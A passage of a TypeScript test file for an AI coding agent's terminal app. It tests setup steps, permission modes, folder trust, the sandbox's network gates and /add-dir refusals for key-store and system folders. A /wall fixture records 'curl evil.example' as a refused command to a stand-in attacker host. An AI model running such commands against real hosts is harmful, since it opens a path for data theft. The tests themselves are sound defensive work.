  const t = await firstSteps({ stored: { anthropic: 'unreadable' }, start: false })
  opened.run = null
  t.store.submit('/config')
  const picker = await t.step('config')
  expect(picker.rows[0]?.detail).toBe('Anthropic key')
})

test('/config lists the five settings and each row opens its step', async () => {
  const t = await firstSteps({ env: { ANTHROPIC_API_KEY: 'a'.repeat(30) }, start: false })
  opened.run = null
  t.store.submit('/config')
  const picker = await t.step('config')
  expect(picker.title).toBe('Settings · enter changes one')
  expect(pairs(picker)).toEqual([
    ['Ways to run models', 'Anthropic key'],
    ['Model', 'anthropic/claude-haiku-5-5'],
    ['Theme', 'auto (night)'],
    ['Mode at start', 'ask'],
    ['Still spinner', 'off'],
  ])
  for (const [id, kind] of [
    ['ways', 'login'],
    ['model', 'model'],
    ['theme', 'theme'],
  ] as const) {
    t.store.pick(id)
    await t.step(kind)
    t.store.pick(null)
    await waitFor(t.store, (s) => !s.picker)
    t.store.submit('/config')
    await t.step('config')
  }
  t.store.pick('spinner')
  const again = await t.step('config')
  expect(again.rows[4]?.detail).toBe('on')
  expect(t.store.get().reducedMotion).toBe(true)
  expect(t.config().reducedMotion).toBe(true)
})

for (const [name, route, at] of [
  ['the provider list', null, 'provider'],
  ['the key field', 'anthropic', 'key'],
  ['the address field', 'openai-chat', 'address'],
] as const) {
  test(`quitting at ${name} of the first run settles`, async () => {
    const t = await firstSteps({ start: false })
    void t.store.setup()
    await t.step('welcome')
    t.store.pick('key')
    await t.step('provider')
    if (route) {
      t.store.pick(route)
      await t.step(at)
    }
    expect(await Promise.race([t.store.quit().then(() => 'quit'), settles(3000)])).toBe('quit')
  })
}

test('quitting during a sign-in of the first run settles', async () => {
  const t = await firstSteps({ start: false })
  void t.store.setup()
  await t.step('welcome')
  t.store.pick('polytrope')
  await t.step('login')
  expect(await Promise.race([t.store.quit().then(() => 'quit'), settles(3000)])).toBe('quit')
})
const settles = (ms: number) => new Promise((r) => setTimeout(() => r('hung'), ms))

test('the Polytrope account’s models show their prices in the first run', async () => {
  const t = await firstSteps({
    who: { email: 'ada@example.com', leftUsd: 1 },
    accountModels: async () => [GATEWAY],
  })
  opened.run = null
  await t.step('welcome')
  t.store.pick('polytrope')
  const models = await t.step('model')
  expect(models.rows[0]?.detail).toBe('$0.10 in · $0.50 out a million tokens')
})

test('a failed account listing is said, not hidden', async () => {
  const t = await firstSteps({
    who: { email: 'ada@example.com', leftUsd: 1 },
    accountModels: async () => {
      throw new Error('offline')
    },
  })
  await t.step('welcome')
  t.store.pick('polytrope')
  await t.step('model')
  expect(textsOf(t.store.get())).toContain("Polytrope's models could not be listed: offline")
})

test('esc at the model step counts the real default, not a --model that is not remembered', async () => {
  // The session runs openai/… from --model with a stored key, but the default is Anthropic's, which has none.
  const t = await firstSteps({
    model: `openai/${openaiRoute.suggested}`,
    stored: { openai: 'o'.repeat(30) },
  })
  await t.step('welcome')
  t.store.pick('key')
  await t.step('provider')
  t.store.pick('openai-chat')
  await t.step('address')
  t.store.pick('input', 'https://api.example.com/v1')
  await t.step('key')
  t.store.pick('input', SENTINEL)
  await t.step('modelname')
  t.store.pick(null)
  await waitFor(t.store, (s) => !s.picker)
  await t.store.quit()
  expect(t.config().setup).toBeUndefined()
})

test('the theme preview follows the cursor and esc puts the theme back, saving nothing', async () => {
  const t = await firstSteps({ env: { OPENAI_API_KEY: 'o'.repeat(30) } })
  await t.step('welcome')
  t.store.pick('env:openai')
  await t.step('model')
  t.store.pick(`openai/${openaiRoute.suggested}`)
  await t.step('theme')
  const before = t.store.get().theme
  t.store.move('day')
  expect(t.store.get().theme).toBe('day')
  t.store.pick(null)
  await waitFor(t.store, (s) => !s.picker)
  expect(t.store.get().theme).toBe(before)
  expect(t.config().theme).toBeUndefined()
})

for (const [name, steps] of [
  ['the welcome picker', async () => {}],
  [
    'the model step',
    async (t: Awaited<ReturnType<typeof firstSteps>>) => {
      t.store.pick('env:openai')
      await t.step('model')
    },
  ],
] as const) {
  test(`quitting at ${name} with a key held writes setup before quit resolves`, async () => {
    const t = await firstSteps({ start: false, env: { OPENAI_API_KEY: 'o'.repeat(30) } })
    void t.store.setup()
    await t.step('welcome')
    await steps(t)
    await t.store.quit()
    expect(t.config().setup).toBe(SETUP)
  })
}

test('/status lists only the home file in a folder not trusted', async () => {
  await writeFile(join(home, 'AGENTS.md'), 'Keep replies short.')
  await writeFile(join(work, 'AGENTS.md'), 'Use tabs.')
  const { send } = streamed([[reply('Done.')]])
  const { store } = await makeStore(send, { trust: { now: false, set: async () => {} } })
  store.submit('/status')
  const text = (await lastNotice(store, 1)) ?? ''
  expect(text).toContain('Instructions, loaded with the first message:')
  expect(text).toContain(join(home, 'AGENTS.md'))
  expect(text).not.toContain(join(work, 'AGENTS.md'))
})

describe('/permissions and /add-dir', () => {
  const TITLE = 'Permissions · enter changes or forgets one'
  const ASK_ROW = 'ask · shift+tab switches · Full access: /permissions full'
  const AUTO_ROW = 'auto · shift+tab switches · Full access: /permissions full'
  const IN_AUTO = 'on (bwrap) · any site, registries, .git read-only'
  const IN_ASK = 'on (bwrap) · registries and the hosts below, .git read-only'
  const TRUSTED =
    'This folder is trusted. Its instruction files are read from the next new session: /clear starts one.'
  /** A folder as the person reads it: under the home folder, with ~. */
  const shown = (dir: string) =>
    dir === homedir()
      ? '~'
      : dir.startsWith(`${homedir()}/`)
        ? `~${dir.slice(homedir().length)}`
        : dir
  const notices = (s: State) => s.items.flatMap((i) => (i.kind === 'notice' ? [i.text] : []))
  const rowsOf = (picker: { rows: { label: string; detail?: string }[] }) =>
    picker.rows.map((r) => [r.label, r.detail ?? ''])
  /** A store on a fake containment whose sandbox has said, in the mode asked. */
  const viewOn = async (
    fake: ReturnType<typeof fakeContainment>,
    o: Partial<Parameters<typeof createStore>[0]> = {},
  ) => {
    const made = await makeStore(scripted([]).send, { contain: async () => fake, ...o })
    await waitFor(made.store, (s) => s.header.sandbox !== 'starting')
    return made.store
  }
  const open = async (store: Store, command = '/permissions') => {
    store.submit(command)
    return waitFor(store, (s) => (s.picker?.kind === 'sandbox' ? s.picker : undefined))
  }
  const pickRow = async (store: Store, label: string, command = '/permissions') => {
    const picker = await open(store, command)
    store.pick(picker.rows.find((r) => r.label === label)?.id ?? null)
  }

  test('/permissions lists the mode, the folder, the sandbox, then what is remembered', async () => {
    const shared = join(homedir(), 'code', 'shared')
    const fake = fakeContainment(
      { platform: 'bwrap' },
      { folders: [shared], commands: ['git push', 'gh pr create'] },
    )
    const store = await viewOn(fake, { trust: { now: true, set: vi.fn() } })
    store.setMode('auto', 'local')
    const picker = await open(store)
    expect(picker.title).toBe(TITLE)
    expect(rowsOf(picker)).toEqual([
      ['Mode', AUTO_ROW],
      ['This folder', `${shown(work)} · trusted`],
      ['Sandbox', IN_AUTO],
      ['folder  ·  ~/code/shared', ''],
      ['command ·  git push', ''],
      ['command ·  gh pr create', ''],
    ])
    store.pick(null)
    // In Ask the sandbox reaches only the registries and the hosts allowed.
    store.setMode('ask', 'local')
    expect(rowsOf(await open(store)).slice(0, 3)).toEqual([
      ['Mode', ASK_ROW],
      ['This folder', `${shown(work)} · trusted`],
      ['Sandbox', IN_ASK],
    ])
    store.pick(null)
  })

  test('/permissions lists a folder added for this run alone, which enter does not forget', async () => {
    const shared = join(homedir(), 'code', 'shared')
    const once = join(homedir(), 'code', 'once')
    const fake = fakeContainment({ platform: 'bwrap' }, { folders: [shared] })
    const store = await viewOn({ ...fake, folders: () => [shared, once] })
    const picker = await open(store)
    expect(rowsOf(picker).slice(3)).toEqual([
      ['folder  ·  ~/code/shared', ''],
      ['folder  ·  ~/code/once', 'for this run'],
    ])
    store.pick(picker.rows.find((r) => r.label === 'folder  ·  ~/code/once')?.id ?? null)
    await waitFor(store, (s) => s.picker === null)
    expect(fake.forgotten).toEqual([])
    expect(notices(store.get()).filter((l) => l.startsWith('Forgot'))).toEqual([])
  })

  test('/permissions says a folder not trusted, a wide folder, a sandbox that cannot run, and Full access', async () => {
    const untrusted = await viewOn(fakeContainment({ platform: 'bwrap' }), {
      trust: { now: false, set: vi.fn() },
    })
    expect(rowsOf(await open(untrusted))[1]).toEqual([
      'This folder',
      `${shown(work)} · not trusted`,
    ])
    untrusted.pick(null)

    const wide = await viewOn({
      ...fakeContainment({ platform: 'bwrap' }),
      folder: { wide: 'home' },
    })
    // The trust answer shows too, since enter on the row flips it.
    expect(rowsOf(await open(wide))[1]).toEqual([
      'This folder',
      `${shown(work)} · trusted · read-only to commands`,
    ])
    wide.pick(null)

    // Where nothing holds it read-only: no sandbox, or Full access.
    const loose = await viewOn({
      ...fakeContainment({ unavailable: 'no bubblewrap' }),
      folder: { wide: 'home' },
    })
    expect(rowsOf(await open(loose))[1]).toEqual(['This folder', `${shown(work)} · trusted · wide`])
    loose.pick(null)
    const wideFull = await viewOn(
      { ...fakeContainment({ platform: 'bwrap' }), folder: { wide: 'home' } },
      { mode: 'full' },
    )
    expect(rowsOf(await open(wideFull))[1]).toEqual([
      'This folder',
      `${shown(work)} · trusted · wide`,
    ])
    wideFull.pick(null)

    const cannot = await viewOn(fakeContainment({ unavailable: 'no bubblewrap' }))
    expect(rowsOf(await open(cannot))[2]).toEqual(['Sandbox', 'cannot run here: no bubblewrap'])
    cannot.pick(null)

    const full = await viewOn(fakeContainment({ platform: 'bwrap' }), { mode: 'full' })
    expect(rowsOf(await open(full)).slice(0, 3)).toEqual([
      ['Mode', 'full access · shift+tab for Ask'],
      ['This folder', `${shown(work)} · trusted`],
      ['Sandbox', 'off · Full access'],
    ])
    full.pick(null)
  })

  test('/sandbox opens the same view', async () => {
    const store = await viewOn(
      fakeContainment({ platform: 'bwrap' }, { hosts: ['github.com:443'] }),
    )
    const picker = await open(store, '/sandbox')
    expect(picker.title).toBe(TITLE)
    expect(rowsOf(picker)).toEqual([
      ['Mode', ASK_ROW],
      ['This folder', `${shown(work)} · trusted`],
      ['Sandbox', IN_ASK],
      ['network ·  github.com:443', ''],
    ])
    store.pick(null)
  })

  test('/permissions auto and /permissions ask set the mode by name', async () => {
    const store = await viewOn(fakeContainment({ platform: 'bwrap' }))
    store.submit('/permissions auto')
    await waitFor(store, (s) => s.status.mode === 'auto')
    expect(notices(store.get()).at(-1)).toBe(
      '  What would leave the sandbox is refused; /allow permits it. shift+tab for Ask.',
    )
    store.submit('/permissions ask')
    await waitFor(store, (s) => s.status.mode === 'ask')
    expect(notices(store.get()).at(-1)).toBe(
      '● Ask. What steps outside the sandbox asks first. shift+tab for Auto.',
    )
    store.submit('/permissions sometimes')
    expect(await lastNotice(store, 4)).toBe('/permissions takes ask, auto or full.')
    // Enter on the mode's row switches Ask and Auto.
    await pickRow(store, 'Mode')
    await waitFor(store, (s) => s.status.mode === 'auto')
    await pickRow(store, 'Mode')
    await waitFor(store, (s) => s.status.mode === 'ask')
  })

  test('/permissions full asks its card', async () => {
    const store = await viewOn(fakeContainment({ platform: 'bwrap' }))
    store.submit('/permissions full')
    const card = await waitFor(store, (s) => s.card)
    expect(card).toMatchObject({ kind: 'confirm', title: 'Turn on Full access?' })
    store.answer('once')
    await waitFor(store, (s) => s.status.full)
    // Enter on the mode's row in Full access goes to Ask, as shift+tab does.
    await pickRow(store, 'Mode')
    await waitFor(store, (s) => !s.status.full)
    expect(store.get().status.mode).toBe('ask')
  })

  test('/permissions full from another device is text to the model: it asks nothing and changes nothing', async () => {
    const { send, bodies } = scripted([[reply('only text')]])
    // No sandbox here: the message's turn runs, and the fake containment runs none.
    const { store } = await makeStore(send)
    expect(store.submitRemote('iPhone', '/permissions full')).toBe(true)
    await waitFor(store, (s) => !s.busy && s.items.some((i) => i.kind === 'receipt'))
    expect(JSON.stringify(bodies[0]?.input)).toContain('/permissions full')
    expect(store.get().card).toBeNull()
    expect(store.get().picker).toBeNull()
    expect(store.get().status).toMatchObject({ mode: 'ask', full: false })
  })

  test('enter on a folder forgets it; enter on This folder trusts it', async () => {
    const shared = join(homedir(), 'code', 'shared')
    const fake = fakeContainment({ platform: 'bwrap' }, { folders: [shared] })
    const set = vi.fn(async () => {})
    const store = await viewOn(fake, { trust: { now: false, set } })
    await pickRow(store, 'folder  ·  ~/code/shared')
    expect(await lastNotice(store, 1)).toBe(
      'Forgot folder · ~/code/shared; commands and edits there ask again.',
    )
    expect(fake.forgotten).toEqual([['folders', shared]])
    await pickRow(store, 'This folder')
    expect(await lastNotice(store, 2)).toBe(TRUSTED)
    expect(set).toHaveBeenCalledWith(true)
    expect(store.get().folder.trusted).toBe(true)
    // Trusted now, Auto may be set.
    store.submit('/permissions auto')
    await waitFor(store, (s) => s.status.mode === 'auto')
  })

  test('taking trust back in Auto, and in Full access, goes to Ask', async () => {
    const set = vi.fn(async () => {})
    const store = await viewOn(fakeContainment({ platform: 'bwrap' }), {
      trust: { now: true, set },
    })
    store.setMode('auto', 'local')
    await pickRow(store, 'This folder')
    await waitFor(store, (s) => !s.folder.trusted)
    expect(set).toHaveBeenLastCalledWith(false)
    expect(store.get().status.mode).toBe('ask')
    // The next turn already leaves the folder's files out (run.ts builds the instructions again): no /clear.
    expect(notices(store.get())).toContain(
      'This folder is not trusted now. Its instruction files are left out from the next turn.',
    )
    expect(notices(store.get())).toContain(
      '● Ask. What steps outside the sandbox asks first. shift+tab for Auto.',
    )

    const full = await viewOn(fakeContainment({ platform: 'bwrap' }), {
      trust: { now: true, set },
      mode: 'full',
    })
    expect(full.get().status.full).toBe(true)
    await pickRow(full, 'This folder')
    await waitFor(full, (s) => !s.folder.trusted)
    expect(full.get().status).toMatchObject({ mode: 'ask', full: false })
  })

  test('a folder is trusted only by a key at this terminal; from another device /permissions is text', async () => {
    const REFUSED = 'A folder is trusted only by a key at this terminal.'
    const set = vi.fn(async () => {})
    const piped = await viewOn(fakeContainment({ platform: 'bwrap' }), {
      trust: { now: false, set },
      piped: true,
    })
    await pickRow(piped, 'This folder')
    expect(await lastNotice(piped, 1)).toBe(REFUSED)
    const { send, bodies } = scripted([[reply('only text')]])
    const { store: remote } = await makeStore(send, { trust: { now: false, set } })
    expect(remote.submitRemote('iPhone', '/permissions')).toBe(true)
    await waitFor(remote, (s) => !s.busy && s.items.some((i) => i.kind === 'receipt'))
    expect(JSON.stringify(bodies[0]?.input)).toContain('/permissions')
    expect(remote.get().picker).toBeNull()
    expect(set).not.toHaveBeenCalled()
    expect(remote.get().folder.trusted).toBe(false)

    // Taking trust back narrows what may happen: at this terminal it needs no more than the row.
    const back = await viewOn(fakeContainment({ platform: 'bwrap' }), {
      trust: { now: true, set },
    })
    await pickRow(back, 'This folder')
    await waitFor(back, (s) => !s.folder.trusted)
    expect(set).toHaveBeenCalledWith(false)
  })

  describe('/wall', () => {
    const record = (over: Partial<CrossingRecord>): CrossingRecord => ({
      at: Date.now(),
      to: 'registry.npmjs.org',
      kind: 'host',
      open: true,
      how: 'standing',
      command: 'pnpm install',
      session: 's',
      ...over,
    })
    const gates = async (store: Store) => {
      const picker = await open(store, '/wall')
      return picker.rows.map((r) => [r.label, r.detail])
    }

    test('lists the hosts opened here and those reached or refused, each with its use', async () => {
      await addCrossings(home, work, [
        record({}),
        record({ to: 'pypi.org', command: 'pip install zod-to' }),
        record({ to: 'api.example.com', how: 'always', command: 'curl api.example.com' }),
        record({ to: 'evil.example', open: false, how: 'no', command: 'curl evil.example' }),
        record({ to: 'once.example', how: 'once', command: 'curl once.example' }),
        record({ to: 'outside the sandbox', kind: 'command', how: 'once', command: 'git push' }),
      ])
      const store = await viewOn(
        fakeContainment(
          { platform: 'bwrap' },
          { hosts: ['api.example.com:443', 'old.example:8443'] },
        ),
      )
      expect(await gates(store)).toEqual([
        [
          'api.example.com',
          expect.stringMatching(/^today \d\d:\d\d · 1 crossing · curl api\.example\.com$/),
        ],
        ['old.example:8443', 'always · 0 crossings · not used yet'],
        // Every registry is one gate, open from the start; its last crossing names the one reached.
        ['package registries', 'always open · 2 crossings · pip install zod-to · pypi.org'],
        ['once.example', 'asks each time · 1 crossing · curl once.example'],
        ['evil.example', 'refused once · 0 crossings · curl evil.example'],
      ])
      const picker = store.get().picker
      expect(picker?.screen).toBe('wall')
      expect(picker?.foot?.join('\n')).toContain('1 command went outside the sandbox')
      // Only an open gate has its line through the wall; a refused one ends at it.
      expect(picker?.rows.map((r) => [!!r.cells?.crossed, !!r.cells?.shut])).toEqual([
        [true, false],
        [true, false],
        [true, false],
        [false, false],
        [false, true],
      ])
      expect(store.get().gates).toEqual(['api.example.com:443', 'old.example:8443'])
    })

    test('the header counts the gates /wall lists open, in every mode', async () => {
      const wallOf = async (hosts: string[], o: Parameters<typeof viewOn>[1], go?: string) => {
        const store = await viewOn(fakeContainment({ platform: 'bwrap' }, { hosts }), o)
        if (go) store.submit(go)
        const picker = await open(store, '/wall')
        const header = headerLines(store.get(), 112)
          .map((line) => line.map((span) => span.text).join(''))
          .find((line) => /^.* wall {2}/.test(line))
        return {
          header: header?.match(/ wall {2}([\w ]*\w)/)?.[1],
          title: picker.title,
          open: picker.rows.filter((r) => r.cells?.crossed).length,
        }
      }
      const asks = 'Gates: the hosts commands in this project reach without asking'
      expect(await wallOf([], {})).toEqual({ header: '1 gate open', title: asks, open: 1 })
      // The same host with an address of its own is one gate.
      const two = ['api.example.com:443', 'api.example.com:443 (local 10.0.0.2)', 'b.example:80']
      expect(await wallOf(two, {})).toEqual({ header: '3 gates open', title: asks, open: 3 })
      // A registry opened by hand is in the registries' gate already; one of this name on the own network is not.
      expect(await wallOf(['pypi.org:443'], {})).toMatchObject({ header: '1 gate open', open: 1 })
      const mirror = await wallOf(['pypi.org:443 (local 10.0.0.2)'], {})
      expect(mirror).toMatchObject({ header: '2 gates open', open: 2 })
      expect(await wallOf(two, { mode: 'auto' })).toEqual({
        header: 'any site',
        title: 'Gates: in Auto, any site is reached without asking',
        open: 3,
      })
      // A plan reaches only what is open already, whatever the mode.
      expect(await wallOf(two, { mode: 'auto' }, '/plan')).toEqual({
        header: '3 gates open',
        title: asks,
        open: 3,
      })
      expect(await wallOf(two, { mode: 'full' })).toEqual({
        header: 'down',
        title: 'Gates: the wall is down, every host is reached without one',
        open: 0,
      })
    })

    test('ctrl+x closes the chosen one, which asks again; ctrl+n opens the host typed', async () => {
      const fake = fakeContainment({ platform: 'bwrap' }, { hosts: ['api.example.com:443'] })
      const store = await viewOn(fake)
      await open(store, '/wall')
      store.pick('api.example.com', undefined, 'x')
      expect(await lastNotice(store, 1)).toBe(
        'Closed the gate to api.example.com; it asks again next time.',
      )
      expect(fake.forgotten).toEqual([['hosts', 'api.example.com:443']])
      await waitFor(store, (s) => s.picker?.rows[0]?.label === 'package registries')
      expect(store.get().gates).toEqual([])
      // No gate of the person's own to close: that key is not offered.
      expect(store.get().picker?.keys?.map((k) => k.key)).toEqual(['n'])
      store.pick('package registries', undefined, 'n')
      await waitFor(store, (s) => s.picker?.input === 'plain')
      store.pick('input', 'docs.example.com')
      expect(await lastNotice(store, 2)).toBe(
        'Opened a gate to docs.example.com: commands in this project reach it without asking.',
      )
      await waitFor(store, (s) => s.gates.includes('docs.example.com:443') && s.picker?.keys)
      // Opened by hand: since now, and nothing crossed.
      expect(await gates(store)).toEqual([
        [
          'docs.example.com',
          expect.stringMatching(/^today \d\d:\d\d · 0 crossings · not used yet$/),
        ],
        ['package registries', 'always open · 0 crossings · not used yet'],
      ])
      // The registries' gate is nobody's to close.
      store.pick('package registries', undefined, 'x')
      expect(await lastNotice(store, 3)).toBe('The package registries are always open.')
      expect(store.get().gates).toEqual(['docs.example.com:443'])
    })

    test('over a card it opens and closes with the card still waiting, and follows its own lists', async () => {
      const store = await viewOn(
        fakeContainment({ platform: 'bwrap' }, { hosts: ['api.example.com:443'] }),
      )
      store.wallOverCard()
      expect(store.get().picker).toBeNull()
      const answered = vi.fn()
      const request: AskRequest = {
        id: 'net',
        kind: 'network_host',
        title: 'Let a command of this session reach new.example:443.',
        rule: "network: this host is not in this project's list",
        target: 'new.example:443',
        sources: [],
        options: ['once', 'always', 'no'],
      }
      void store.asker.ask(request, new AbortController().signal).then(answered)
      const { cardSeq } = await waitFor(store, (s) => (s.card ? s : undefined))
      // From the key on, also while the list is read, no other key finds the card.
      const aside = () => expect(cardAside(store.get()).card).toBeNull()
      store.wallOverCard()
      aside()
      const wall = await waitFor(store, (s) => !s.picker?.busy && s.picker)
      expect(wall).toMatchObject({ screen: 'wall', over: cardSeq })
      store.pick('package registries', undefined, 'x')
      aside()
      await waitFor(store, (s) => s.picker?.keys && !s.picker.busy)
      // Its own lists stand over the card too: the crossings of one gate, a new gate.
      store.pick('api.example.com')
      await waitFor(store, (s) => s.picker?.title.startsWith('api.example.com'))
      expect(store.get().picker?.over).toBe(cardSeq)
      store.pick(null)
      aside()
      await waitFor(store, (s) => s.picker?.keys)
      store.pick('api.example.com', undefined, 'n')
      await waitFor(store, (s) => s.picker?.input === 'plain')
      expect(store.get().picker?.over).toBe(cardSeq)
      // The very host the card asks about is opened: the card still waits for its own answer.
      store.pick('input', 'new.example')
      await waitFor(store, (s) => s.gates.includes('new.example:443') && s.picker?.keys)
      expect(store.get().card?.id).toBe('net')
      store.pick(null)
      expect(store.get().card?.id).toBe('net')
      expect(answered).not.toHaveBeenCalled()
      // A list that was open when the card came is not lost to it.
      store.expandStep()
      expect(notices(store.get()).at(-1)).toBe(
        "The whole card:\nHeld by network: this host is not in this project's list\nLet a command of this session reach new.example:443.\nhost  new.example:443",
      )
      expect(store.answer('no', undefined, cardSeq)).toBe(true)
      await vi.waitFor(() => expect(answered).toHaveBeenCalledWith('no'))
      store.submit('/permissions')
      const list = await waitFor(store, (s) => s.picker)
      store.asker.ask(request, new AbortController().signal).catch(() => {})
      await waitFor(store, (s) => s.card)
      store.wallOverCard()
      expect(store.get().picker).toBe(list)
      expect(notices(store.get()).at(-1)).toBe(
        'A list is open under this card: answer the card first.',
      )
    })

    test('counts the uncommitted files commands may not write, as the next command would list them', async () => {
      const cwd = await mkdtemp(join(work, 'repo-'))
      const git = (...args: string[]) =>
        execFileSync('git', ['-C', cwd, '-c', 'user.name=t', '-c', 'user.email=t@t', ...args])
      const footOf = async (store: Store) => {
        const said = (await open(store, '/wall')).foot?.join('\n') ?? ''
        store.pick(null)
        return said
      }
      git('init', '-q', '-b', 'main')
      await writeFile(join(cwd, 'a.txt'), 'a')
      git('add', '.')
      git('commit', '-q', '-m', 'x')
      const session = await openSession({ home, cwd })
      const store = await viewOn(fakeContainment({ platform: 'bwrap' }), { cwd, session })
      const foot = () => footOf(store)
      expect(await foot()).not.toContain('uncommitted')
      // One whose name is no text cannot be held, and that is said though it is the only one. A Mac's
      // disk takes no such name (EILSEQ).
      if (process.platform === 'linux') {
        const odd = Buffer.concat([Buffer.from(join(cwd, 'x')), Buffer.from([0xff])])
        await writeFile(odd, 'mine')
        expect(await foot()).toContain('  1 uncommitted file   not held: commands can write')
        await rm(odd)
      }
      await writeFile(join(cwd, 'a.txt'), 'mine')
      expect(await foot()).toContain('  1 uncommitted file   read-only to commands')
      await writeFile(join(cwd, 'b.txt'), 'mine too')
      expect(await foot()).toContain('  2 uncommitted files   read-only to commands')
      // Another repository in its place is not trusted, so git is not asked and what was held stays held.
      await rm(join(cwd, '.git'), { recursive: true })
      git('init', '-q')
      expect(await foot()).toContain('  2 uncommitted files   read-only to commands')
      await rm(join(cwd, 'a.txt'))
      await rm(join(cwd, 'b.txt'))
      expect(await foot()).toMatch(/your uncommitted files {3}not held: /)
      // Outside git nothing is held, so nothing is said.
      const outside = await viewOn(fakeContainment({ platform: 'bwrap' }))
      expect(await footOf(outside)).not.toContain('uncommitted')
    })

    test('with an own key it names the host the model is reached at, with Polytrope none', async () => {
      const said = async (model: string, baseUrl?: string) => {
        const store = await viewOn(fakeContainment({ platform: 'bwrap' }), { model, baseUrl })
        return (await open(store, '/wall')).foot?.find((line) => line.includes('with your key'))
      }
      vi.stubEnv('ANTHROPIC_BASE_URL', '')
      expect(await said('anthropic/claude-haiku-5-5')).toBe(
        '  api.anthropic.com   the model, with your key',
      )
      expect(await said('openai-chat/x', 'http://localhost:8080/v1')).toBe(
        '  localhost:8080   the model, with your key',
      )
      expect(await said('polytrope/auto')).toBeUndefined()
      vi.stubEnv('ANTHROPIC_BASE_URL', 'https://proxy.example/v1')
      expect(await said('anthropic/claude-haiku-5-5')).toContain('  proxy.example ')
    })

    test('with no sandbox it says there is no wall; up ends Full access', async () => {
      const none = await viewOn(fakeContainment({ unavailable: 'bubblewrap is not installed' }))
      none.submit('/wall')
      const said = await waitFor(none, (s) =>
        notices(s).find((line) => line.startsWith('There is no wall here')),
      )
      expect(said).toContain('since the sandbox cannot run: bubblewrap is not installed')
      expect(none.get().picker).toBeNull()
      const full = await viewOn(fakeContainment({ platform: 'bwrap' }), { mode: 'full' })
      await waitFor(full, (s) => s.status.full)
      expect((await open(full, '/wall')).title).toBe(
        'Gates: the wall is down, every host is reached without one',
      )
      full.pick(null)
      full.submit('/wall up')
      await waitFor(full, (s) => !s.status.full)
      expect(full.get().status.mode).toBe('ask')
      full.submit('/wall up')
      await waitFor(full, (s) => notices(s).includes('The wall is up.'))
    })

    test('/wall up during a turn in Full access counts from its end, and says so each time', async () => {
      let end = () => {}
      const hold = new Promise<void>((resolve) => {
        end = resolve
      })
      const { store } = await makeStore(scripted([{ output: [reply('done')], hold }]).send, {
        contain: async () => fakeContainment({ platform: 'bwrap' }),
        mode: 'full',
      })
      await waitFor(store, (s) => s.status.full && s.header.sandbox === 'on')
      store.submit('go')
      await waitFor(store, (s) => s.status.turnFull)
      store.submit('/wall up')
      await waitFor(store, (s) => !s.status.full)
      expect(notices(store.get()).at(-1)).toBe(
        '● Ask, from the next turn. This turn stays in Full access until it ends.',
      )
      store.submit('/wall up')
      await waitFor(store, (s) =>
        notices(s).includes('The wall is back up as soon as this turn ends.'),
      )
      expect(store.get().status.turnFull).toBe(true)
      expect((await open(store, '/wall')).foot?.[0]).toBe(
        'Full access is on: nothing here is held until this turn ends.',
      )
      end()
      await waitFor(store, (s) => !s.busy)
      expect(store.get().status.turnFull).toBeNull()
    })

    test('during a turn the wall holds: Full access asked for meanwhile takes nothing down, and past 500 files it says so', async () => {
      const { store, session } = await makeStore(
        scripted([{ output: [reply('done')], hold: new Promise(() => {}) }]).send,
        { contain: async () => fakeContainment({ platform: 'bwrap' }) },
      )
      await waitFor(store, (s) => s.header.sandbox === 'on')
      store.submit('go')
      await waitFor(store, (s) => s.status.turnFull === false)
      // As the turn's last command left it: as many as are ever held, so there may be more.
      const shell = join(session.dir, 'shell')
      await mkdir(shell, { recursive: true })
      const files = Array.from({ length: 500 }, (_, i) => join(work, `${i}.txt`))
      await writeFile(join(shell, 'held.json'), JSON.stringify(files))
      store.submit('/permissions full')
      await waitFor(store, (s) => s.card)
      store.answer('once')
      await waitFor(store, (s) => s.status.full)
      const { title, foot } = await open(store, '/wall')
      expect(title).toBe('Gates: the hosts commands in this project reach without asking')
      expect(foot).toContain(
        '  500 uncommitted files   read-only to commands, edits go through the edit tool',
      )
      expect(foot).toContain('  any more of them   not held: commands can write')
      store.pick(null)
      store.interrupt()
    })
  })

  describe('/add-dir', () => {
    /** A home folder of the person's own for these tests: what /add-dir refuses and makes is judged against it. */
    let person: string
    // Each test gets a home folder of its own, outside the temporary folder, which no folder may be under.
    beforeEach(async () => {
      person = await realpath(await mkdtemp(join(work, '..', 'stellarator-person-')))
      vi.stubEnv('HOME', person)
    })
    afterEach(async () => {
      await rm(person, { recursive: true, force: true })
    })
    const real = async (o: { cwd?: string; piped?: boolean; send?: Send } = {}) => {
      const cwd = o.cwd ?? work
      const session = await openSession({ home, cwd })
      const made = await makeStore(o.send ?? scripted([]).send, {
        cwd,
        session,
        contain: (sessionDir) => openContainment({ cwd, home, sessionDir }),
        ...(o.piped && { piped: true }),
      })
      await waitFor(made.store, (s) => s.header.sandbox !== 'starting')
      return made.store
    }
    const added = (store: Store) =>
      waitFor(store, (s) => {
        const all = notices(s)
        const at = all.findIndex((l) => l.startsWith('✓ Added'))
        return at < 0 || at + 1 >= all.length ? undefined : all.slice(at, at + 2)
      })

    test('/add-dir adds a folder and says the spec’s two lines', async () => {
      await mkdir(join(person, 'code', 'shared'), { recursive: true })
      const store = await real()
      store.submit('/add-dir ~/code/shared')
      expect(await added(store)).toEqual([
        '✓ Added ~/code/shared. Commands and edits work there as in this folder.',
        '  Your uncommitted work there is not held. /permissions lists and removes it.',
      ])
      expect((await openPermissions(home, work)).remembered.folders).toEqual([
        join(person, 'code', 'shared'),
      ])
      // /permissions lists it.
      const picker = await open(store)
      expect(picker.rows.map((r) => r.label)).toContain('folder  ·  ~/code/shared')
      store.pick(null)
    })

    test('/add-dir from a wide folder ends its first line at "work there."', async () => {
      await mkdir(join(person, 'notes'))
      const store = await real({ cwd: person })
      store.submit('/add-dir notes')
      expect((await added(store))[0]).toBe('✓ Added ~/notes. Commands and edits work there.')
    })

    test.each([
      [
        'a file',
        () => writeFile(join(person, 'code', 'shared'), ''),
        '~/code/shared',
        '~/code/shared is not a folder.',
      ],
      ['the home folder', async () => {}, '~', '~ cannot be added: it is your home folder.'],
      [
        'a folder that holds a key store',
        async () => {},
        '~/.config',
        '~/.config cannot be added: keys and passwords are kept inside it.',
      ],
      [
        'a folder inside this one',
        async () => {},
        '~/code/app/src',
        '~/code/app/src is already inside this folder.',
      ],
      [
        'a hidden folder of the home folder',
        async () => {},
        '~/.config/x',
        '~/.config/x cannot be added: it is in a hidden folder of your home folder, where programs keep their settings.',
      ],
      [
        "a system folder of this platform's programs",
        async () => {},
        SYSTEM_DIRS[0] as string,
        `${SYSTEM_DIRS[0]} cannot be added: it is a system folder.`,
      ],
      [
        'the parent of this folder',
        async () => {},
        '~/code',
